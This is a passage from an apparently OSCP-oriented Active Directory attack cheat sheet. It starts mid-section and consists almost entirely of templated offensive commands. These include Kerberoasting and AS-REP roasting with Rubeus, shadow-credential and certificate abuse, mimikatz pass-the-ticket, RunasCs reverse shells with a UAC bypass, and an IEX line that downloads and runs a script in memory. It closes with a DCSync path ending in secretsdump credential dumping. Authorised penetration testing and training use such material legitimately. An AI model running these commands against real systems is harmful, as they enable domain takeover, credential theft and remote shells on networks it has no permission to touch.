bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get object 'Domain Admins' --attr member       # list Domain Admin members
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get object '<TARGET_USER>' --attr accountExpires  # read account expiration as Windows FILETIME

# ADD
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' add groupMember '<GROUP>' '<USERNAME>'  # add a user to a group
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' add uac '<USERNAME>' DONT_REQ_PREAUTH     # enable AS-REP roasting by disabling preauthentication

# SET
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' set restore 'CN=<NAME>\0ADEL:<OBJECT_GUID>,CN=Deleted Objects,DC=<DOMAIN>,DC=<TLD>'  # restore a deleted object using its exact tombstone DN
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' set password '<TARGET_USER>' '<NEW_PASSWORD>'  # reset an AD user password when permitted
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' add uac '<TARGET_USER>' -f ACCOUNTDISABLE     # disable a user account
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' remove uac '<TARGET_USER>' -f ACCOUNTDISABLE  # enable a user account
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' set object '<TARGET_USER>' accountExpires -v '<WINDOWS_FILETIME>'  # set account expiration
```

## AD DNS

```bash
python3 dnstool.py -u '<DOMAIN>\<ACCOUNT>$' --hashes ':<NTLM_HASH>' -r <HOSTNAME>.<DOMAIN> -a add -d <LHOST> <DC_IP>    # add AD-integrated DNS A record
python3 dnstool.py -u '<DOMAIN>\<ACCOUNT>$' --hashes ':<NTLM_HASH>' -r <HOSTNAME>.<DOMAIN> -a remove <DC_IP>            # remove AD-integrated DNS record
nslookup <HOSTNAME>.<DOMAIN> <DC_IP>                                                                                    # verify DNS record from DC
```

## Shadow credentials

```bash
certipy-ad shadow auto -u '<USERNAME>@<DOMAIN>' -k -account '<ACCOUNT>$' -dc-ip <DC_IP> -target <DC_FQDN>                    # Abuses shadow credentials to obtain Kerberos auth as a target account. GenericWrite
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'add' --filename <OBJECT>    # add shadow credentials
python3 gettgtpkinit.py <DOMAIN>/<USERNAME> -cert-pfx <USERNAME>.pfx -pfx-pass '<PASSWORD>' <USERNAME>.ccache                # request TGT with PFX
export KRB5CCNAME=<USERNAME>.ccache                                                                                          # use generated ccache
python3 getnthash.py <DOMAIN>/<USERNAME> -key <KEY>                                                                          # recover NT hash from PKINIT key
```

## PassTheCert

```bash
certipy-ad cert -pfx <CERTIFICATE>.pfx -nokey -out <CERTIFICATE>.crt                                                                                                                 # extract certificate from PFX
certipy-ad cert -pfx <CERTIFICATE>.pfx -nocert -out <CERTIFICATE>.key                                                                                                                # extract private key from PFX
python3 passthecert.py -domain '<DOMAIN>' -dc-host '<DOMAIN>' -action 'modify_user' -target '<USERNAME>' -new-pass '<PASSWORD>' -crt ./<CERTIFICATE>.crt -key ./<CERTIFICATE>.key    # modify user via certificate auth
```

## Rubeus

```bash
.\Rubeus.exe dump /nowrap                                                      # dump Kerberos tickets
.\Rubeus.exe asreproast /nowrap                                                # perform AS-REP roasting
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast                             # perform Kerberoasting
.\Rubeus.exe tgtdeleg /nowrap                                                  # request delegated TGT
.\Rubeus.exe asktgt /user:Administrator /certificate:<CERT> /getcredentials    # request TGT with certificate
.\Rubeus.exe ptt /ticket:<KIRBI_FILE>                                          # pass Kerberos ticket
```

**Pass-the-ticket (mimikatz):** on the source, `kerberos::tgt` to list and `kerberos::list /export` to save the `.kirbi`; copy it to the new system, then `kerberos::ptt <file>.kirbi` to load it into memory (`klist`/`kerberos::list` to confirm) and use any Kerberos-aware tool (e.g. PsExec) as that identity. On Linux, `export KRB5CCNAME=<file>.ccache` instead of `ptt`.

![[OSCP/_images/pass-the-ticket-mimikatz-walkthrough.png|Pass-the-ticket with mimikatz: list the TGT, export it, load it on a new system, verify, then execute as the imported identity]]

## RunasCs

```bash
.\RunasCs.exe <USERNAME> <PASSWORD> cmd.exe -r <LHOST>:<LPORT>                    # run reverse shell as user
.\RunasCs.exe <USERNAME> <PASSWORD> cmd.exe -r <LHOST>:<LPORT> --bypass-uac       # run reverse shell with UAC bypass
.\RunasCs.exe -d <DOMAIN> "<USERNAME>" '<PASSWORD>' cmd.exe -r <LHOST>:<LPORT>    # run domain user reverse shell
```

## Seatbelt

```bash
.\Seatbelt.exe -group=system    # run the system-focused checks
.\Seatbelt.exe -group=all       # run every Seatbelt check
IEX(IWR -UseBasicParsing http://<HOST>/Invoke-Seatbelt.ps1); Invoke-Seatbelt -Command "-group=system"  # load the PowerShell port in memory and run the system checks
```

## PrivescCheck

```bash
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"                                                                         # run PrivescCheck
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"    # run extended PrivescCheck report
```

## Account operators group → DCSync path

```bash
net user <USERNAME> <PASSWORD> /add /domain                 # add domain user
net group "Exchange Windows Permissions" /add <USERNAME>    # add user to Exchange Windows Permissions
# Import PowerView, then:
Add-DomainObjectAcl -Credential $cred -TargetIdentity "DC=<DOMAIN>,DC=<DOMAIN>" -PrincipalIdentity <USERNAME> -Rights DCSync    # grant DCSync rights
impacket-secretsdump '<USERNAME>:<PASSWORD>@<RHOST>'                                                                            # dump domain secrets with new rights
```

## WSUS testing

```bash
sudo apt install pipx python3-nftables                   # install wsuks prerequisites on Debian/Kali
pipx ensurepath                                          # ensure pipx-installed tools are in PATH
pipx install wsuks --system-site-packages                # install WSUS testing helper in isolated environment
sudo wsuks --help                                        # show WSUS testing options
wget https://live.sysinternals.com/tools/PsExec64.exe    # download PsExec64 for authorized lab payload testing
```

## Rpcclient

```bash
rpcclient -U "" <RHOST>                                                   # connect anonymously to RPC
rpcclient -U '<USERNAME>%<PASSWORD>' <RHOST> -c enumdomusers              # enumerate domain users
rpcclient -U '<USERNAME>%<PASSWORD>' <RHOST> -c "queryuser <USERNAME>"    # query user details
rpcclient -U '<USERNAME>%<PASSWORD>' <RHOST> -c "netshareenumall"         # enumerate SMB shares
```
